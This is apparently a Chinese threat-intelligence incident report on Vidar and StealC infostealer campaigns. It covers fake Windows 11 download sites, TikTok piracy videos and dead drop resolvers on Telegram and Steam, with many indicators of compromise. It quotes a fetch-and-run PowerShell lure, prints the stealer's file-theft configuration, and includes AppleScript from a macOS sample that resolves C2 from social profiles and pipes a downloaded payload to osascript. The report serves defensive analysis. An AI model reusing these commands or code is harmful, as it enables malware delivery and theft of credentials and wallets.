# [事件] Vidar Stealer 330MB膨胀ISO、TikTok盗版视频与Telegram死信箱C2

* **攻击类型**：信息窃密木马投递与凭据收割（仿冒官方下载站投递膨胀 ISO + 短视频平台声画诱导执行 PowerShell + 社交平台死信箱 Dead Drop Resolver 动态解析 C2）
* **活跃时间与地区**：2022年4月20日起（Zscaler 披露仿冒 Windows 11/Photoshop 战役）延续至 2025–2026年（Trend Micro 披露 TikTok 盗版软件视频投递 Vidar 与 StealC 战役） · 全球 Windows 用户 · 膨胀 ISO 体积突破 330 MB（真实 PE32 载荷仅约 3.3 MB，其余为填充字节）；TikTok 单条盗版激活视频获超 20,000 点赞、100+ 评论及近 500,000 次观看（涉及 `@gitallowed`、`@zane.houghton`、`@allaivo2`、`@sysglow.wow`、`@alexfixpc`、`@digitaldreams771` 等至少 6 个账号）
* **涉事软件与样本**：伪装 Microsoft Windows 11 安装镜像、Microsoft Teams、Adobe Photoshop Creative Cloud、Windows OS/Microsoft Office/CapCut/Spotify 激活工具；恶意家族 Vidar Stealer（含 `51.8` / `51.9` 版本）、StealC；仿冒域名与分发 URL 包括 `ms-win11[.]com`、`ms-win11.midlandscancer[.]com`、`win11-serv4[.]com`、`win11-serv[.]com`、`win11install[.]com`、`ms-teams-app[.]net`、`github.com/AdobeInstal`、`files.getsnyper[.]com/files/{msteams,windows11,msteamsww}/Setup.iso`、`allaivo[.]me/spotify`、`amssh[.]co/file.exe`、`amssh[.]co/script.ps1`；死信箱（DDR）包括 `t.me/btc20220425`（频道名 `btc_stacking`）、`t.me/mm20220428`、`ieji.de/@ronxik213`、`koyu.space/@ronxik123`、`steamcommunity[.]com/profiles/76561199846773220`、`t[.]me/v00rd`；真实 C2 包括 `195.201.250.209`、`107.189.11.124`、`5.252.178.50`、`91[.]92[.]46[.]70/1032c730725d1721[.]php`、`49[.]12[.]113[.]201`、`116[.]202[.]6[.]216`；被盗过期 AVAST 代码签名证书；哈希包括 MD5 `52c47fdda399b011b163812c46ea94a6`（Setup.iso）、`6352540cf679dfec21aff6bd9dee3770`、`da82d43043c101f25633c258f527c9d5`、`e9a3562f3851dd2dba27f90b5b2d15c0`、`6ae17cb76cdf097d4dc4fcccfb5abd8a`、`66cf4ebdceedecd9214caab7ca87908d`（`update.zip`），SHA-256 `b8d9821a478f1a377095867aeb2038c464cc59ed31a4c7413ff768f2e14d3886`、`3bb81c977bb34fadb3bdeac7e61193dd009725783fb2cf453e15ced70fc39e9b`、`afc72f0d8f24657d0090566ebda910a3be89d4bdd68b029a99a19d146d63adc5`。另在本语料库中归档有跨平台双死信箱机制对照样本 `MacStealer-DualDDR`（macOS Universal Fat Mach-O，SHA-256 `e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a`，样本总库路径 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-DualDDR_e2b2f42878db_e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-DualDDR_e2b2f42878dbbb41.macho`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒官网下载门户与短视频激活教程引流

* **行为序列与强迫交互**：
  1. **变体 A（仿冒系统/软件下载门户，Zscaler 披露）**：2022年4月20日起，攻击者注册 `ms-win11[.]com`、`win11install[.]com`、`ms-teams-app[.]net` 等仿冒域名，高仿微软 Windows 11 官方下载页与 Teams 安装入口，并在 GitHub（`https://github.com/AdobeInstal`）托管带后门的 Adobe Photoshop Creative Cloud 安装包。
  2. **变体 B（TikTok 声画教程诱导，Trend Micro 披露）**：2025–2026年，攻击者通过 `@gitallowed` 等多个 TikTok 账号批量发布疑似由 AI 生成的无人出镜（faceless）教程视频，以“免费激活 Windows、Office、CapCut 或解锁 Spotify 高级版”为诱饵。由于平台页面本身不存在任何恶意代码或超链接，所有指令均通过视频画面与 AI 合成语音口述传递，规避了传统网页脚本扫描与链接过滤。其中一条教唆运行 PowerShell 激活 Spotify 的视频获得了超 20,000 次点赞与近 500,000 次浏览。
* **真实诱骗原话 / 界面文案**：

> **【TikTok 短视频屏幕与语音操作指令原话（Trend Micro 披露）】**
> * `"Press Windows + R"`（按下 Windows + R 键）
> * `"Type powershell and press Enter"`（输入 powershell 并按回车键）
> * `"Execute the following command: iex (irm hxxps://allaivo[.]me/spotify)"`（执行以下命令：`iex (irm hxxps://allaivo[.]me/spotify)`）

#### 阶段 2：文件体积膨胀、失窃证书签名与 Defender 排除项落地

* **行为序列与强迫交互**：
  1. **ISO 载荷膨胀规避（Zscaler 案例）**：受害者从 `files.getsnyper[.]com` 下载超过 300 MB 的 `Setup.iso` 并双击挂载运行其中的 PE32 可执行文件。该样本真实可执行体仅约 3.3 MB，攻击者使用 Themida 加壳并在文件尾部人工填充大量 `0x10` 字节将体积膨胀至 330 MB 以上，以此突破网络沙箱与安全网关的文件体积扫描上限；同时使用 2019 年泄露的已过期 AVAST 代码签名证书对二进制进行伪装签名。
  2. **PowerShell 静默排杀与持久化（TikTok 案例）**：用户按视频步骤执行 `iex (irm hxxps://allaivo[.]me/spotify)` 后，远程脚本立即在 `%APPDATA%` 与 `%LOCALAPPDATA%` 下创建隐藏目录并将其加入 Windows Defender 排除列表，随后带重试逻辑拉取 `hxxps://amssh[.]co/file.exe`（Vidar 或 StealC 本体）以隐藏提权进程方式启动，并下载 `hxxps://amssh[.]co/script[.]ps1` 写入注册表启动项建立持久化，最后删除临时目录以清除取证痕迹。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：社交平台死信箱（Dead Drop Resolver）动态解析真实 C2

* **行为序列与强迫交互**：
  1. Vidar 样本在静态配置中并不直接硬编码全部活跃 C2，而是写入高信誉合法社交平台的个人主页或频道 URL 作为第一阶段“死信箱（Dead Drop Resolver, DDR）”，例如 Telegram 频道（`t.me/btc20220425`、`t.me/mm20220428`、`t[.]me/v00rd`）、去中心化微博客 Mastodon 实例账号（`ieji.de/@ronxik213`、`koyu.space/@ronxik123`）以及 Steam 个人主页（`steamcommunity[.]com/profiles/76561199846773220`）。
  2. 样本运行后请求上述合法平台页面，利用静态配置的标记词（`URL marker: hello`）从频道简介或个人签名中剥离出当前可用的真实 C2 IP 地址（如 `195.201.250.209`、`107.189.11.124`），从而绕过传统网络边界对新注册恶意域名的封锁；即便旧 C2 被查封，攻击者只需编辑社交主页简介即可完成全网肉鸡 C2 切换。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（Zscaler 报告仅给出样本内部解析逻辑描述：“Both of the hardcoded URLs are from social media sites. However, they are used as a dead drop resolver as a first stage.”）。

#### 阶段 4：拉取合法依赖库离线解密并批量收割浏览器、2FA 与加密钱包

* **行为序列与强迫交互**：
  1. 连上真实 C2 后，Vidar 下载下发的动态窃密配置（默认全功能配置 `1,1,1,1,1,1,1,1,1,1,250,Default;%DESKTOP%\;*.txt:*.dat:*wallet*.*:*2fa*.*:*backup*.*:*code*.*:*password*.*:*auth*.*:*google*.*:*utc*.*:*UTC*.*:*crypt*.*:*key*.*;50;true;movies:music:mp3;`）以及 `update.zip`（MD5 `66cf4ebdceedecd9214caab7ca87908d`）。
  2. 解压出 7 个合法动态链接库（`freebl3.dll`、`mozglue.dll`、`msvcp140.dll`、`nss3.dll`、`softokn3.dll`、`sqlite3.dll`、`vcruntime140.dll`），调用其中的 `NSS_Init`、`PK11SDR_Decrypt`、`CryptUnprotectData` 与 `BCryptDecrypt` 等接口解密浏览器与凭证库。
  3. 全面搜刮 Chrome/Edge/Firefox/Opera/Brave 等数十款浏览器的 `Login Data`、`Cookies`、`Web Data`（信用卡与自动填充）、Authy Desktop 两步验证数据、Telegram Desktop `tdata` 会话文件、FileZilla/Pidgin/Thunderbird 配置，以及 Exodus、Electrum、Atomic、Binance、Coinomi、Monero、Ethereum、MultiDoge、Jaxx 等加密货币钱包文件与桌面文档，随后截取屏幕画面并打包回传至 C2。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Vidar 静态配置与 DLL 依赖链（Zscaler 逆向实证）**：
  * 样本 `6352540cf679dfec21aff6bd9dee3770`（Version `51.9`、Profile `670`、Profile ID `739`）通过填充 `0x10` 字节将 3.3 MB PE32 膨胀至 >330 MB；借助 `C:\ProgramData\nss3.dll` 与 `sqlite3.dll` 离线解析浏览器加密数据库及 `VaultOpenVault` / `VaultGetItem` 读取系统凭据保管库。
  * TikTok 战役监控特征：终端异常启动 PowerShell 并执行 `iex (irm https://...)` 内存加载脚本及添加 Defender 排除目录操作。
* **关联跨平台双死信箱（Dual-DDR）对照实样（`MacStealer-DualDDR`，SHA-256 `e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a`）**：
  * 101,536 字节 macOS Universal Fat Mach-O（Magic `cafebabe00000002`，同时支持 `x86_64` 与 `arm64`，无正式开发者证书），由本语料库作为“社交平台双死信箱抗查封架构”跨平台对照样本归档（与上述 Windows Vidar 战役并非同一二进制家族，属同构 C2 寻址技战术对照）。
  * 二进制内嵌明文 AppleScript，同时集成 **Telegram 机器人** 与 **Steam 社区个人主页** 作为互为冗余的双死信箱，解析活动域名后执行 `curl ... | osascript` 并写入 LaunchAgents 持久化：
  ```applescript
  property BuildTXD: "3becfb33490122224b7328caaad4b324"
  set domain to do shell script "curl -s https://t.me/phefuckxiabot | sed -n 's/.*<span dir=\"auto\">\\([^<]*\\)<\\/span>.*/\\1/p'"
  set urlresult to "http://" & domain & "/api.php?check=1"
  ...
  set domain to do shell script "curl -s https://steamcommunity.com/id/phefuckxia | sed -n 's/.*<span class=\\\"actual_persona_name\\\">\\([^<]*\\)<\\/span>.*/\\1/p'"
  ...
  set startsrc to "curl -s " & quoted form of (activedomain & "get.php?oid=" & BuildTXD) & " | osascript"
  ```
  * 持久化配置通过 `launchctl load ~/Library/LaunchAgents/com.%s.hprtegdysfovlnga.plist` 加载，执行体指向 `/usr/bin/osascript`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Vidar distributed through backdoored Windows 11 downloads and abusing Telegram - Zscaler ThreatLabz](https://www.zscaler.com/jp/blogs/security-research/vidar-distributed-through-backdoored-windows-11-downloads-and-abusing)
  * [TikTok Videos Promise Pirated Apps, Deliver Vidar and StealC Infostealers - Trend Micro (2025)](https://www.trendmicro.com/es_es/research/25/e/tiktok-videos-infostealers.html)
* **真实下载样本**（跨平台双死信箱机制对照归档）：
  * MalwareBazaar 归档：[e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a](https://bazaar.abuse.ch/sample/e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a/)
  * 完整 SHA-256：`e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a`（归档包 SHA-256 `ad2518573824ca0755bb014df73b68cc4ddfc87c984415741cfa2d02e82e89d1`）
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-DualDDR_e2b2f42878db_e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-DualDDR_e2b2f42878dbbb41.macho`
  * 本地语料解包路径：`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\e2b2f42878dbbb41\inner_extracted\e2b2f428_e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a.macho`
